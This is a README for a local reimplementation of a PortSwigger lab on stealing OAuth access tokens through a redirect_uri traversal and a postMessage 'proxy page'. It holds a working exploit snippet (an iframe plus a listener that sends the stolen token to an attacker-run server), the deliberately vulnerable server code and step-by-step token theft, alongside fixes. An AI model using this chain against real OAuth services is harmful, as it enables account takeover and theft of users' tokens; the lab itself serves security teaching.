# Lab: Stealing OAuth access tokens via a proxy page

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Objective:** chain a directory-traversal `redirect_uri` bypass with a vulnerable `postMessage` on the blog's comment-form iframe (a "proxy page") to steal the admin's access token, call `/me`, and submit the admin's API key.
>
> **Account:** social `wiener:peter` · Victim uses Chrome (the postMessage hop is browser-side).

A white-box recreation: one process plays the **blog** (`blog.lvh.me:4500`), the **social network** (`social.lvh.me:4500`) and the **exploit server** (`exploit.lvh.me:4500`), routed by Host header.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Site | URL | Role |
|---|---|---|
| Blog | http://blog.lvh.me:4500 | client app; comment form served as an iframe (the proxy page) |
| Social network | http://social.lvh.me:4500 | OAuth provider (implicit flow, prefix-only redirect_uri validation) |
| Exploit server | http://exploit.lvh.me:4500 | iframe + listener script, access log at `/log` |

```bash
python tests/verify_proxy_page.py   # full chain (plain Python, no deps)
```

---

## 2. The challenge

Two independent flaws, chained:

1. **Flawed `redirect_uri` whitelist** (as in the previous lab) — prefix check only, no path normalization, so `/oauth-callback/../post/comment/comment-form` passes. The implicit flow then lands the access token in the **fragment** of the comment-form page.
2. **The proxy page** — the comment form is an iframe whose script `postMessage`s `window.location.href` — **including the fragment** — to its parent window with `targetOrigin: '*'` (any origin). Normally the parent is the blog post page; nothing stops the attacker from being the parent instead.

Chain: attacker hosts an iframe of `/auth?...redirect_uri=<blog>/oauth-callback/../post/comment/comment-form&response_type=token`. The victim's browser (with an active social session) loads it → the token lands in the comment-form page's fragment *inside the attacker's page* → the `postMessage` hands the full URL (token included) to the attacker's listener → logged.

---

## 3. Step-by-step solution (mirrors the official one)

1. Study the OAuth flow — implicit flow; token arrives at `/oauth-callback#access_token=…`.
2. Confirm the `redirect_uri` directory traversal (external domains blocked; `/../` accepted).
3. Audit the blog: the comment form is an iframe page that postMessages its `window.location.href` to `'*'`.
4. On the exploit server, host the iframe + listener:

```html
<iframe src="http://social…/auth?client_id=…&redirect_uri=http://blog…/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-1552239120&scope=openid%20profile%20email"></iframe>
<script>
    window.addEventListener('message', function(e) {
        fetch("/" + encodeURIComponent(e.data.data))
    }, false)
</script>
```

5. View the exploit — the log shows the full comment-form URL **with the token fragment**.
6. Deliver to the victim; copy their token from the log (mind the URL-encoding!).
7. `GET /me` with `Authorization: Bearer STOLEN` → the admin's `apikey` → submit.

Raw transcript ([evidence/raw-proxy-page-transcript.txt](evidence/raw-proxy-page-transcript.txt)).

> ⚠ The postMessage hop is browser-side. The local test simulates it in pure HTTP ("the browser runs the comment-form script" = POST the full href, fragment included, to the exploit server — exactly what the listener's `fetch()` does). Point a real Chrome at the exploit page to watch it live.

---

## 4. White-box: the vulnerable code

**The prefix-only, non-normalizing whitelist** (`server.py` → `social_auth`):

```python
if not redirect_uri.startswith(BLOG_ORIGIN + "/"):
    return web.Response(status=400, text="redirect_uri not allowed")
# "/oauth-callback/../post/comment/comment-form" PASSES: no normalization
```

**The proxy page** (`server.py` → `comment_form`):

```html
<script>
    window.parent.postMessage({data: window.location.href}, '*');
</script>
```

Whatever lands in this page's URL — including the implicit-flow token fragment — is broadcast to **any** parent origin.

Data flow:

```
victim → attacker page (/exploit)
   └─ iframe: /auth?redirect_uri=…/oauth-callback/../post/comment/comment-form&response_type=token
        → 302 blog /post/comment/comment-form#access_token=VICTIM-TOKEN
        → comment-form script: postMessage({data: href(#token)}, '*')
   ← parent (attacker) receives the message
   └─ listener: fetch('/' + encodeURIComponent(e.data.data)) → access log
attacker → GET /me (Bearer VICTIM-TOKEN) → admin apikey → submit → solved
```

The exploit requires four conditions: the traversal bypass + the token in a URL fragment + a page that reflects the fragment into a `postMessage` to `'*'` + a parent the attacker controls.

---

## 5. The fixes

| Layer | Flaw | Fix |
|---|---|---|
| redirect_uri | prefix check, no normalization | exact match after RFC 3986 normalization |
| postMessage | `targetOrigin: '*'` | always pass the explicit origin (`https://blog…`) |
| Proxy page | broadcasts `location.href` (fragment included) | never send the full href; send only whitelisted fields |
| Flow | implicit tokens in URLs | authorization-code + PKCE with a backend channel |

---

## 6. Learning checklist

- [ ] Explain why the token fragment is invisible to servers yet stealable via `postMessage`.
- [ ] Chain the `redirect_uri` traversal with the comment-form proxy page.
- [ ] Capture the victim's token through the listener script's log entry.
- [ ] Use the token against `/me` and submit the admin's API key.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Stealing OAuth access tokens via a proxy page](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page).*